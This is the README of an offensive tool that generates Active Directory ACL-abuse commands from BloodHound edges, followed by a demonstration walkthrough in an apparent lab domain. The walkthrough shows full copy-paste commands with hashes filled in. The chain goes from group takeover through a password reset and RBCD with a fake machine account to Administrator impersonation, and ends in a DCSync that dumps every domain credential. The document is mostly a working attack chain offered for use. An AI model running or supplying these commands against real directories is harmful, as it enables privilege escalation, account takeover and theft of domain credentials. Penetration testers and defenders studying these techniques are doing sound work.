## AbuseACE

```
python3 AbuseACE.py WriteOwner -e u2g -c 'john.doe:4f622f4cd4284a887228940e2ff4e709' -H -t 'IT Staff' -d acme.local --dc 192.168.56.10
```

![](screenshots/output.png)

Generate ready to run AD ACL abuse commands from a BloodHound edge. You feed it the ACE (Access Control Entry), the direction, the credential you control, and the target and it prints the technique/s and respective commands to abuse that ACE with credentials already filled in, grouped by tool, so you can copy-paste straight into your terminal.

BloodHound CE already does a great job showing abuses and commands on the sidebar when clicking an ACE, but this tool fills the commands with your actual data, and can be a nice alternative to identify abuses and steps via command line.

It generates commands only. It does not run anything or touch the network. The actual tools (below) must be installed separately.

## Why

After BloodHound hands you a path, the slow part is remembering and checking notes/references for the exact command for x ACE against x object type, then hand editing creds into every line. AbuseACE turns "I have `WriteOwner` from this user to that group" into the full `own → grant → add-member` command sequence, auth pre-filled.

## Model

- ACEs map to abuses, many-to-many. The full-control cluster (`GenericAll`/`WriteDacl`/`WriteOwner`/`Owns`) resolves to an escalation prefix + a target-type abuse menu, narrower edges map straight to their abuse.
- ACE names match BloodHound CE (`AddSelf`, `AddKeyCredentialLink`, `AddAllowedToAct`, …) so you type what you see in the UI. Common aliases are also accepted.
- Auth is rendered per tool, so password / NT hash / Kerberos is handled once and formatted correctly for each tool.

## Requirements

- Python 3
- Whichever tools you actually use. Commands are templated for: [bloodyAD](https://github.com/CravateRouge/bloodyAD), [Impacket](https://github.com/fortra/impacket), `net rpc` (Samba), [ldap_shell](https://github.com/PShlyundin/ldap_shell), [Certipy](https://github.com/ly4k/Certipy), [pywhisker](https://github.com/ShutdownRepo/pywhisker), [targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast), [gMSADumper](https://github.com/micahvandeusen/gMSADumper), [NetExec](https://github.com/Pennyw0rth/NetExec) (`nxc`), [pyGPOAbuse](https://github.com/Hackndo/pyGPOAbuse), etc.

## Usage

```
python3 AbuseACE.py <ACE> -e <from2to> -c '<principal:secret>' -t <target> -d <domain> --dc <ip> [options]
```

### Arguments

| Flag                 | Description                                                    |
| -------------------- | -------------------------------------------------------------- |
| `EDGE`               | The ACL control / ACE (BloodHound CE name, see `--list`)       |
| `-e`, `--edge`       | Direction token `<from>2<to>`, e.g. `u2g`                      |
| `--from` / `--to`    | Set controller / target type explicitly (overrides `-e`)       |
| `-c`, `--controller` | Controlled principal as `name:secret` (plaintext / NT / LM:NT) |
| `-H`, `--hash`       | Treat the secret as an NT hash                                 |
| `-k`, `--kerberos`   | Use a Kerberos ccache (`KRB5CCNAME`)                           |
| `-t`, `--target`     | Target object (sAMAccountName / name)                          |
| `-m`, `--member`     | Beneficiary principal (default: the controller)                |
| `-d`, `--domain`     | Domain name                                                    |
| `--dc`               | DC IP                                                          |
| `--dc-host`          | DC FQDN (needed for Kerberos / certipy / kerberoast)           |
| `--new-pass`         | Password to set in reset actions (default `Newp@ssw0rd!`)      |
| `--fake-computer`    | Fake computer for RBCD when `from`=user (default `ATTACK01$`)  |
| `--fake-pass`        | Password for the fake computer                                 |
| `--spn`              | Fake SPN for manual targeted kerberoast                        |
| `--tool`             | Only show these tools (repeatable)                             |
| `--no-color`         | Disable color (auto-off when piped)                            |
| `--list`             | List supported edges and exit                                  |

### Edge direction (`-e`)

A single token `<from>2<to>` using these letters:

```
u=user  g=group  c=computer  d=domain  o=ou  p=gpo  t=template  m=gmsa
```

`from` = the principal you control, `to` = the object the ACE sits on. The target type drives which abuses are shown. `from` mostly affects auth (a computer controller gets a trailing `$`) and a couple of edges like RBCD. If `-e` is omitted, the target type is inferred when unambiguous (e.g. `DCSync`→domain, `ReadGMSAPassword`→gmsa), otherwise pass `-e` or `--to`. Example: `-e u2g` = user to group.

### Authentication

One credential, rendered correctly per tool:

- **Password:** `-c 'user:P@ss'`
- **NT hash:** `-c 'user:<NT>'` +  `-H` - emits pass-the-hash syntax per tool
- **Kerberos:** `-k` (uses `KRB5CCNAME`) - `net` variants are dropped since it can't use it

## Supported ACEs

Run `python3 AbuseACE.py --list`. Named as BloodHound CE shows them:

- **Object control:** `GenericAll`, `GenericWrite`, `WriteDacl`, `WriteOwner`, `Owns`
- **Targeted abuse:** `AddSelf`, `AddMember`, `ForceChangePassword`, `AddKeyCredentialLink` (Shadow Credentials), `AddAllowedToAct` (RBCD, also `WriteAccountRestrictions`), `WriteSPN` (Targeted Kerberoast), `AllExtendedRights`
- **Credential read / replication:** `ReadLAPSPassword`, `ReadGMSAPassword`, `DCSync` (`GetChanges` + `GetChangesAll`)

## Examples

```bash
# WriteOwner: user -> group  (own -> grant FullControl -> add member)
python3 AbuseACE.py WriteOwner -e u2g -c 'tyron.lannister:Lannister123' -t 'IT Staff' -d sevenkingdoms.local --dc 192.168.56.10

# GenericAll: user -> computer  (RBCD / shadow creds / LAPS) with an NT hash
python3 AbuseACE.py GenericAll -e u2c -c 'jon.snow:31d6cfe0d16ae931b73c59d7e0c089c0' -H -t WS01 -d north.sevenkingdoms.local --dc 192.168.56.11 --dc-host dc01.north.sevenkingdoms.local

# AddAllowedToAct from a computer you already control (no fake machine needed)
python3 AbuseACE.py AddAllowedToAct -e c2c -c 'WS02$:<NT>' -H -t WS01 -d north.local --dc 192.168.56.11

# WriteDacl over the domain -> DCSync
python3 AbuseACE.py WriteDacl -e u2d -c 'john.doe:pass123' -d acme.local --dc 192.168.56.12

# AddSelf to a group, verifying membership afterwards
python3 AbuseACE.py AddSelf -e u2g -c 'arya.stark:love123' -t 'Domain Admins' -d north.local --dc 192.168.56.11

# Only show bloodyAD commands
python3 AbuseACE.py GenericAll -e u2u -c 'sam:Tarly123' -t maester --tool bloodyad -d north.local --dc 192.168.56.11
```

## Notes

- **Placeholders stay visible.** Values that can't be derived are left as clearly-marked placeholders to fill in: `<GPO_GUID>`, `<OU_DN>`, the pywhisker `.pfx` path, and `<domain>`/`<DC_IP>`/`<DC_HOST_FQDN>` if you omit `-d`/`--dc`/`--dc-host`.
- **RBCD direction matters.** `from`=computer delegates from your controlled machine account, `from`=user creates a fake computer with `addcomputer.py` and therefore needs `MachineAccountQuota > 0` (the output reminds you to check `-M maq`).
- **GenericWrite vs full control.** `GenericWrite` deliberately omits password reset (that's an extended right, not a property write), it shows shadow creds, targeted kerberoast, ASREPRoast, and logon-script instead.
- **Argument spellings drift between tool versions.** Treat the output as a strong starting point and confirm against the versions installed in your environment.

---
### Demonstration

##### AddMember

Analyzing with BloodHound find controlled user `lord.varys` is a member of `Small Council` group and this group holds `AddMember` over `Dragonstone` group.

![](screenshots/01_BH_AddMember.png.png)

Specify ACE and fill commands with **AbuseACE**

```
python3 AbuseACE.py AddMember -e u2g -c 'lord.varys:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59' -H -t Dragonstone --dc 192.168.56.10 -d sevenkingdoms.local
```

![](screenshots/02_AA_AddMember.png.png)

Using `bloodyAD`

```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u lord.varys -p ':52ff2a79823d81d6a3f4f8261d7acc59' add groupMember
```

![](screenshots/03_BA_AddMember.png.png)

Abused controlled user membership on `Small Council` holding `AddMember` ACE over `Dragonstone` to add itself to affected group. Now `lord.varys` adquires any privilege `Drangonstone` group holds.

##### WriteOwner over group

![](screenshots/04_BH_WriteOwner.png.png)

`Dragonstone` group holds `WriteOwner` ACE over `Kingsguard` group

Specify ACE and fill commands with **AbuseACE**

```
python3 AbuseACE.py WriteOwner -e u2g -c 'lord.varys:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59' -H -t Kingsguard --dc 192.168.56.10 -d sevenkingdoms.local
```

![](screenshots/05_AA_WriteOwner.png.png)

Using `bloodyAD` escalation and abuse

-1. Making controlled user the owner of target group

```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u lord.varys -p ':52ff2a79823d81d6a3f4f8261d7acc59' set owner 'Kingsguard' 'lord.varys'
```

-2. Grant controlled user full control over target group

```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u lord.varys -p ':52ff2a79823d81d6a3f4f8261d7acc59' add genericAll 'Kingsguard' 'lord.varys'
```

-3. Add controlled user to target group

```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u lord.varys -p ':52ff2a79823d81d6a3f4f8261d7acc59' add groupMember 'Kingsguard' 'lord.varys'
```

![](screenshots/06_BA_WriteOwner.png.png)

Now `lord.varys` adquires any privilege `Kingsguard` group holds.

##### GenericAll over user

![](screenshots/07_BH_GenericAll.png.png)

`Kingsguard` group holds GenericAll ACE over `stannis.baratheon` user

Specify ACE and fill commands with **AbuseACE**

```
python3 AbuseACE.py GenericAll -e u2u -c 'lord.varys:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59' -H -t stannis.baratheon --dc 192.168.56.10 -d sevenkingdoms.local
```

![](screenshots/08_AA_GenericAll.png.png)

Will do the most straight forward, reset target user's password. Using `bloodyAD`

```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u lord.varys -p ':52ff2a79823d81d6a3f4f8261d7acc59' set password 'stannis.baratheon' 'Newp@ssw0rd!'
```

![](screenshots/09_BA_GenericAll.png.png)

Password changed

![](screenshots/10_nxc_GenericAll.png.png)

Target user `stannis.baratheon` is now controlled

##### GenericAll over computer account

![](screenshots/11_BH_GenericAll_comp.png.png)

`stannis.baratheon` holds GenericAll ACE over `KINGSLANDING$` computer account, the Domain Controller in this domain.

Specify ACE and fill commands with **AbuseACE**

```
python3 AbuseACE.py GenericAll -e u2c -c 'lord.varys:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59' -H -t 'KINGSLANDING$' --dc 192.168.56.10 -d sevenkingdoms.local --dc-host kingslanding.sevenkingdoms.local
```

![](screenshots/12_AA_GenericAll_comp.png.png)

Abusing with RBCD

Check MAQ: `nxc ldap 192.168.56.10 -u 'lord.varys' -H 52ff2a79823d81d6a3f4f8261d7acc59 -M maq` -> `MachineAccountQuota: 10`

-1. Join an attacker controlled computer to domain (Domain User right)

```
addcomputer.py -computer-name 'ATTACK01$' -computer-pass 'Fakep@ss123' -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Newp@ssw0rd!'
```

-2. Write target computer account attribute `msDS-AllowedToActOnBehalfOfOtherIdentity`

```
rbcd.py -delegate-to 'KINGSLANDING$' -delegate-from 'ATTACK01$' -dc-ip 192.168.56.10 -action write 'sevenkingdoms.local/stannis.baratheon:Newp@ssw0rd!'
```

-3. Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the target computer SMB service SPN `CIFS`

```
getST.py -spn cifs/KINGSLANDING.sevenkingdoms.local -impersonate Administrator -dc-ip 192.168.56.10 'sevenkingdoms.local/ATTACK01$:Fakep@ss123'
```

-4. Export saved ticket and use it to abuse replication rights over domain (DCSync)

```
export KRB5CCNAME=Administrator@cifs_KINGSLANDING.sevenkingdoms.local@SEVENKINGDOMS.LOCAL.ccache
```
```
secretsdump.py -k -no-pass KINGSLANDING.sevenkingdoms.local
```

![](screenshots/13_imp_GenericAll_comp.png.png)

Disclosed all domain credentials, `administrator` (DA), `krbtgt` keys, etc.

---

For use only against systems you own or are explicitly authorized to test. Unauthorized access to computer systems is illegal. Created with the help of Claude Opus 4.8.
